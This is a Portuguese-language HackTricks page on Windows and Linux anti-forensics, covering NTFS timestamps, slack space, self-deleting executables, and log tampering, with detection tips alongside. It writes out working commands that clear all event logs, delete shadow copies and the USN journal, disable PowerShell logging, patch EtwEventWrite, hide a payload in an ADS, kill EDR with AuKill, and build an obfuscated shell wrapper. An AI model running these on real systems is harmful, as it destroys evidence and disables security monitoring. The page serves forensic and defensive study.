# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>Técnicas antiforenses

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>Carimbos de data e hora

Um invasor pode ter interesse em **alterar os carimbos de data e hora dos arquivos** para evitar ser detectado.\
É possível encontrar os carimbos de data e hora na MFT, nos atributos `$STANDARD_INFORMATION` \_\_ e \_\_ `$FILE_NAME`.

Ambos os atributos têm 4 carimbos de data e hora: **modificação**, **acesso**, **criação** e **modificação do registro MFT** (MACE ou MACB).

O **Explorador de Arquivos do Windows** e outras ferramentas exibem as informações de **`$STANDARD_INFORMATION`**.

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp — ferramenta antiforense

Essa ferramenta **modifica** as informações dos carimbos de data e hora em **`$STANDARD_INFORMATION`** **mas** **não** as informações em **`$FILE_NAME`**. Portanto, é possível **identificar** **atividades** **suspeitas**.

### Usnjrnl

O **USN Journal** (Diário do Número de Sequência de Atualização) é um recurso do NTFS (sistema de arquivos Windows NT) que mantém o controle das alterações no volume. A ferramenta [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv) permite examinar essas alterações.

![TimeStomp — ferramenta antiforense — Usnjrnl: O USN Journal (Diário do Número de Sequência de Atualização) é um recurso do NTFS (sistema de arquivos Windows NT) que mantém o controle das alterações no volume. O...](<../../images/image (801).png>)

A imagem anterior mostra a **saída** exibida pela **ferramenta** , na qual é possível observar que algumas **alterações foram realizadas** no arquivo.

### $LogFile

**Todas as alterações de metadados em um sistema de arquivos são registradas** em um processo conhecido como [registro antecipado de gravação](https://en.wikipedia.org/wiki/Write-ahead_logging). Os metadados registrados são mantidos em um arquivo chamado `**$LogFile**`, localizado no diretório raiz de um sistema de arquivos NTFS. Ferramentas como [LogFileParser](https://github.com/jschicht/LogFileParser) podem ser usadas para analisar esse arquivo e identificar alterações.

![Usnjrnl — $LogFile: Todas as alterações de metadados em um sistema de arquivos são registradas em um processo conhecido como registro antecipado de gravação. Os metadados registrados são mantidos em um arquivo chamado $LogFile, localizado na raiz...](<../../images/image (137).png>)

Novamente, na saída da ferramenta é possível ver que **algumas alterações foram realizadas**.

Com a mesma ferramenta, é possível identificar **para que momento os carimbos de data e hora foram alterados**:

![Usnjrnl — $LogFile: Com a mesma ferramenta, é possível identificar para que momento os carimbos de data e hora foram alterados](<../../images/image (1089).png>)

- CTIME: horário de criação do arquivo
- ATIME: horário de modificação do arquivo
- MTIME: Data de modificação do registro MFT do arquivo
- RTIME: Horário de acesso ao arquivo

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>Comparação entre `$STANDARD_INFORMATION` e `$FILE_NAME`

Outra forma de identificar arquivos modificados suspeitos é comparar os horários de ambos os atributos, procurando **inconsistências**.

### <span class="translation-source-anchor" id="nanoseconds"></span>Nanossegundos

Os registros de data e hora do **NTFS** têm uma **precisão** de **100 nanossegundos**. Portanto, encontrar arquivos com registros de data e hora como 2010-10-10 10:10:**00.000:0000 é muito suspeito**.

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace - Ferramenta antiforense

Esta ferramenta pode modificar os atributos `$STARNDAR_INFORMATION` e `$FILE_NAME`. No entanto, a partir do Windows Vista, é necessário que o sistema operacional esteja em execução para modificar essas informações.

## <span class="translation-source-anchor" id="data-hiding"></span>Ocultação de dados

O NTFS usa clusters e um tamanho mínimo de informação. Isso significa que, se um arquivo ocupar um cluster e meio, **a metade restante nunca será usada** até que o arquivo seja excluído. Assim, é possível **ocultar dados nesse espaço residual**.

Existem ferramentas como o slacker que permitem ocultar dados nesse espaço "oculto". No entanto, uma análise de `$logfile` e `$usnjrnl` pode revelar que alguns dados foram adicionados:

![SetMace - Ferramenta antiforense - Ocultação de dados: Existem ferramentas como o slacker que permitem ocultar dados nesse espaço "oculto". No entanto, uma análise de $logfile e $usnjrnl pode revelar que...](<../../images/image (1060).png>)

Em seguida, é possível recuperar o espaço residual usando ferramentas como o FTK Imager. Observe que esse tipo de ferramenta pode salvar o conteúdo ofuscado ou até mesmo criptografado.

## UsbKill

Esta é uma ferramenta que **desliga o computador se for detectada qualquer alteração nas** portas USB.\
Uma forma de descobri-la é inspecionar os processos em execução e **examinar cada script Python em execução**.

## <span class="translation-source-anchor" id="live-linux-distributions"></span>Distribuições Linux live

Essas distribuições são **executadas na memória** RAM. A única forma de detectá-las é **se o sistema de arquivos NTFS estiver montado com permissões de gravação**. Se estiver montado apenas com permissões de leitura, não será possível detectar a intrusão.

## <span class="translation-source-anchor" id="secure-deletion"></span>Exclusão segura

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Autoexclusão atrasada no Windows

Uma imagem do Windows em execução pode ficar bloqueada enquanto o processo está ativo. Um processo pode delegar a exclusão a um processo filho `cmd.exe`, usar `choice` como temporizador e encerrar antes que o shell chegue a `del`. O atraso permite que o processo original libere seu identificador da imagem; é necessário colocar o caminho completo entre aspas quando ele contém espaços.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

Quando esta string é fornecida diretamente como argumento para `cmd.exe`, em vez de ser digitada em outro prompt interativo do `cmd`, use `&` em vez de `^&` e `>nul` em vez de `^>nul`. Isso remove a entrada do diretório; **não é uma eliminação segura** e não remove rastros de execução, tarefas, diário do sistema de arquivos nem outros vestígios forenses. Procure processos `cmd.exe` filhos de curta duração cuja linha de comando combine `choice /T`, `Del` e o caminho da imagem do processo pai.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>Configuração do Windows

É possível desativar vários métodos de registro do Windows para dificultar muito a investigação forense.

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>Desativar carimbos de data e hora — UserAssist

Esta é uma chave do Registro que mantém as datas e horas em que cada executável foi executado pelo usuário.

A desativação do UserAssist exige duas etapas:

1. Defina duas chaves do Registro, `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` e `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled`, como zero para indicar que queremos desativar o UserAssist.
2. Limpe as subárvores do Registro que se parecem com `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>`.

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>Desativar carimbos de data e hora — Prefetch

Isso salvará informações sobre os aplicativos executados com o objetivo de melhorar o desempenho do sistema Windows. No entanto, essas informações também podem ser úteis em investigações forenses.

- Execute `regedit`
- Selecione o caminho do arquivo `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters`
- Clique com o botão direito do mouse em `EnablePrefetcher` e `EnableSuperfetch`
- Selecione Modificar em cada um deles para alterar o valor de 1 (ou 3) para 0
- Reinicie

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>Desativar carimbos de data e hora — hora do último acesso

Sempre que uma pasta é aberta em um volume NTFS em um servidor Windows NT, o sistema **atualiza um campo de carimbo de data e hora em cada pasta listada**, chamado hora do último acesso. Em um volume NTFS muito utilizado, isso pode afetar o desempenho.

1. Abra o Editor do Registro (Regedit.exe).
2. Navegue até `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem`.
3. Procure `NtfsDisableLastAccessUpdate`. Se não existir, adicione esse DWORD e defina seu valor como 1 para desativar o processo.
4. Feche o Editor do Registro e reinicie o servidor.

### <span class="translation-source-anchor" id="delete-usb-history"></span>Excluir histórico de USB

Todas as **entradas de dispositivos USB** são armazenadas no Registro do Windows, na chave do Registro **USBSTOR** , que contém subchaves criadas sempre que você conecta um dispositivo USB ao seu PC ou laptop. Você pode encontrar esta chave aqui: H`KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR`. **Ao excluí-la** , você apagará o histórico de USB.\
Você também pode usar a ferramenta [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html) para garantir que os tenha excluído (e para excluí-los).

Outro arquivo que salva informações sobre os dispositivos USB é o arquivo `setupapi.dev.log` dentro de `C:\Windows\INF`. Ele também deve ser excluído.

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>Desativar cópias de sombra

**Liste** as cópias de sombra com `vssadmin list shadowstorage`\
**Exclua-as** executando `vssadmin delete shadow`

Você também pode excluí-las pela interface gráfica, seguindo as etapas propostas em [https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html)

Para desativar as cópias de sombra, siga [estas etapas](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows):

1. Abra o programa Serviços digitando "services" na caixa de pesquisa de texto depois de clicar no botão Iniciar do Windows.
2. Na lista, localize "Cópia de Sombra de Volume", selecione-a e acesse Propriedades clicando com o botão direito do mouse.
3. Escolha Desativado no menu suspenso "Tipo de inicialização" e confirme a alteração clicando em Aplicar e OK.

Também é possível modificar no Registro a configuração dos arquivos que serão copiados na cópia de sombra `HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>Sobrescrever arquivos excluídos

- Você pode usar uma **ferramenta do Windows**: `cipher /w:C` Isso fará com que o cipher remova todos os dados do espaço em disco não utilizado disponível na unidade C.
- Você também pode usar ferramentas como [**Eraser**](https://eraser.heidi.ie)

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Excluir logs de eventos do Windows

- Windows + R --> eventvwr.msc --> Expanda "Logs do Windows" --> Clique com o botão direito em cada categoria e selecione "Limpar Log"
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Desativar logs de eventos do Windows

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- Na seção Serviços, desative o serviço "Log de Eventos do Windows"
- `WEvtUtil.exec clear-log` ou `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>Desativar $UsnJrnl

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>Adulteração avançada de logs e rastreamentos (2023–2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>Registro de ScriptBlock/Módulo do PowerShell

As versões recentes do Windows 10/11 e do Windows Server mantêm **artefatos forenses detalhados do PowerShell** em
`Microsoft-Windows-PowerShell/Operational` (eventos 4104/4105/4106).  
Os invasores podem desativá-los ou apagá-los em tempo real:

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

Os defensores devem monitorar alterações nessas chaves do Registro e a remoção em grande volume de eventos do PowerShell.

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>Adulteração de patches do ETW (Event Tracing for Windows)

Os produtos de segurança de endpoint dependem muito do ETW. Um método popular de evasão em 2024 consiste em
corrigir `ntdll!EtwEventWrite`/`EtwEventWriteFull` na memória para que cada chamada ETW retorne `STATUS_SUCCESS`
sem emitir o evento:<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

PoCs públicas (por exemplo, `EtwTiSwallow`) implementam a mesma técnica em PowerShell ou C++.  
Como a correção é **local ao processo**, EDRs executados dentro de outros processos podem não detectá-la.<sup>[[5]](#references)</sup>
Detecção: compare o `ntdll` na memória com o do disco, ou intercepte antes do modo de usuário.

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>O retorno dos fluxos de dados alternativos (ADS)

Campanhas de malware em 2023 (por exemplo, loaders do **FIN12** ) foram observadas preparando binários de segundo estágio
dentro de ADS para escapar aos scanners tradicionais:

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

Enumere os fluxos com `dir /R`, `Get-Item -Stream *` ou `streams64.exe` do Sysinternals.
Copiar o arquivo hospedeiro para FAT/exFAT ou por SMB remove o fluxo oculto e pode ser usado
por investigadores para recuperar o payload.

### <span class="translation-source-anchor" id="byovd--aukill-2023"></span>BYOVD e “AuKill” (2023)

O uso de um driver vulnerável próprio é agora uma prática rotineira de **antiforense** em invasões de ransomware
.  
A ferramenta de código aberto **AuKill** carrega um driver assinado, mas vulnerável (`procexp152.sys`) para
suspender ou encerrar sensores de EDR e forenses **antes da criptografia e da destruição dos logs**:<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

O driver é removido em seguida, deixando poucos vestígios.<sup>[[1]](#references)</sup>  
Medidas de mitigação: habilite a lista de bloqueio de drivers vulneráveis da Microsoft (HVCI/SAC)
e gere alertas para a criação de serviços de kernel a partir de caminhos graváveis pelo usuário.

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Antiforense no Linux: autopatching e C2 na nuvem (2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>Autopatching de serviços comprometidos para reduzir a detecção (Linux)
Cada vez mais, os adversários aplicam um “autopatch” em um serviço logo após explorá-lo, tanto para impedir uma nova exploração quanto para suprimir detecções baseadas em vulnerabilidades. A ideia é substituir componentes vulneráveis pelos binários/JARs legítimos mais recentes do upstream, para que os scanners indiquem que o host está atualizado, enquanto a persistência e o C2 permanecem.<sup>[[3]](#references)</sup>

Exemplo: RCE do OpenWire no Apache ActiveMQ (CVE‑2023‑46604).<sup>[[3]](#references)[[4]](#references)</sup>
- Após a exploração, os atacantes baixaram JARs legítimos do Maven Central (repo1.maven.org), excluíram os JARs vulneráveis da instalação do ActiveMQ e reiniciaram o broker.
- Isso encerrou a RCE inicial, mantendo outros pontos de acesso (cron, alterações na configuração do SSH e implantes de C2 separados).

Exemplo operacional (ilustrativo)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

Dicas para análise forense e caça a ameaças
- Verifique se houve substituições não programadas de binários/JARs nos diretórios de serviços:
  - Debian/Ubuntu: `dpkg -V activemq` e compare hashes/caminhos dos arquivos com os espelhos dos repositórios.
  - RHEL/CentOS: `rpm -Va 'activemq*'`
  - Procure versões de JAR presentes no disco que não pertençam ao gerenciador de pacotes, ou links simbólicos atualizados fora de banda.
- Linha do tempo: `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` para correlacionar ctime/mtime com o período do comprometimento.
- Histórico do shell/telemetria de processos: indícios de `curl`/`wget` para `repo1.maven.org` ou outras CDNs de artefatos logo após a exploração inicial.
- Gerenciamento de mudanças: valide quem aplicou o “patch” e por quê, não apenas se há uma versão corrigida.

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>C2 por serviço de nuvem com tokens bearer e stagers anti-análise
A tradecraft observada combinava vários caminhos de C2 de longa duração e empacotamento anti-análise:<sup>[[3]](#references)</sup>
- Carregadores ELF do PyInstaller protegidos por senha para dificultar o sandboxing e a análise estática (por exemplo, PYZ criptografado, extração temporária em `/_MEI*`).
  - Indicadores: resultados de `strings`, como `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS`.
  - Artefatos de execução: extração para `/tmp/_MEI*` ou caminhos personalizados de `--runtime-tmpdir`.
- C2 baseado no Dropbox usando tokens OAuth Bearer embutidos no código
  - Indicadores de rede: `api.dropboxapi.com` / `content.dropboxapi.com` com `Authorization: Bearer <token>`.
  - Investigue no proxy/NetFlow/Zeek/Suricata conexões HTTPS de saída para domínios do Dropbox originadas de cargas de trabalho de servidor que normalmente não sincronizam arquivos.
- C2 paralelo/de contingência por tunelamento (por exemplo, Cloudflare Tunnel `cloudflared`), mantendo o controle se um canal for bloqueado.
  - IOCs de host: processos/unidades `cloudflared`, configuração em `~/.cloudflared/*.json`, conexões de saída na porta 443 para os nós de borda da Cloudflare.

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>Persistência e “reversão do reforço de segurança” para manter o acesso (exemplos no Linux)
Os invasores frequentemente combinam autocorreção com mecanismos duradouros de acesso:<sup>[[3]](#references)</sup>
- Cron/Anacron: alterações no arquivo de configuração `0anacron` em cada diretório `/etc/cron.*/` para execução periódica.
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- Reversão do reforço de segurança da configuração SSH: habilitação de logins de root e alteração dos shells padrão de contas com poucos privilégios.
  - Investigue a habilitação de login de root:
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - Investigue shells interativos suspeitos em contas do sistema (por exemplo, `games`):
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- Artefatos de beacon com nomes aleatórios e curtos (8 caracteres alfabéticos), gravados em disco e que também contatam C2 na nuvem:
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

Os defensores devem correlacionar esses artefatos com a exposição externa e os eventos de aplicação de patches nos serviços para revelar a autorremediação antiforense usada para ocultar a exploração inicial.

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>Execução estática de shell incorporado

Um wrapper de script com um interpretador incorporado e implementações de comandos pode executar operações de shell compatíveis dentro de um único executável, em vez de iniciar `/bin/sh` e processos separados de utilitários. O HimitsuShell compila um binário estático desse tipo com musl. Ao contrário dos [wrappers SHc](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md), seus comandos integrados não precisam iniciar o shell do host nem um processo separado de utilitário. Comandos não compatíveis podem recorrer ao shell do sistema.<sup>[[9]](#references)</sup>

Isso reduz a visibilidade dos processos de shell e dos processos filho de `execve`.<sup>[[9]](#references)</sup> O processo wrapper e suas chamadas de sistema continuam observáveis por meio de tracepoints do kernel, portanto, a alegação do projeto de que é invisível até mesmo ao rastreamento do kernel não deve ser interpretada literalmente.<sup>[[9]](#references)[[11]](#references)</sup>

Para a compilação x86_64 documentada, mantenha a entrada chamada `launcher.sh` e copie-a para o contêiner antes de compilar. A saída é `safeLauncher`:<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

O `compile.sh` público criptografa o script com AES-256-CTR, criptografa o valor de expiração e as chaves/IVs intermediários com AES-256-CBC, converte os arquivos criptografados em matrizes C com `xxd -i` e os vincula a `lib.bc` usando `-static -s`. A chave de criptografia final e o IV também são incorporados; portanto, isso oferece resistência à extração estática casual, mas não é um segredo impossível de recuperar.<sup>[[10]](#references)</sup>

As passagens padrão do LLVM são `-sobf` e `-sub`. Edite `/var/work/compile.sh` antes da compilação para ativar alternativas documentadas, como o achatamento do fluxo de controle (`fla`) ou o fluxo de controle falso (`bcf`).<sup>[[9]](#references)[[10]](#references)</sup>

Teste a compatibilidade dos scripts antes de confiar neste wrapper: o projeto tem como alvo a sintaxe do shell POSIX, alerta que scripts Bash/Zsh podem falhar e informa que comandos fora do conjunto integrado invocam o shell do sistema.<sup>[[9]](#references)</sup>

Para analisar o fluxo de controle achatado, consulte [contornando o fluxo de controle achatado com uma fatia de execução estreita](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice).

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Sophos X-Ops – AuKill: um driver vulnerável armado para desativar EDR (março de 2023)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary – Corrigindo EtwEventWrite para furtividade: detecção e investigação (junho de 2024)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary – Correções para persistência: como o malware Linux DripDropper se propaga pela nuvem](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604 – RCE do Apache ActiveMQ OpenWire (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
- [5] [Ocultando seu .NET - ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs – Descobrindo uma variante do SectopRAT incorporada em software legítimo](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn – comando choice](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn – comando del](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [README do HimitsuShell](https://github.com/HimitsuShell/HimitsuShell)
- [10] [Script de compilação do HimitsuShell](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Histogramas de eventos do kernel Linux e rastreamento de chamadas de sistema](https://docs.kernel.org/trace/histogram.html)
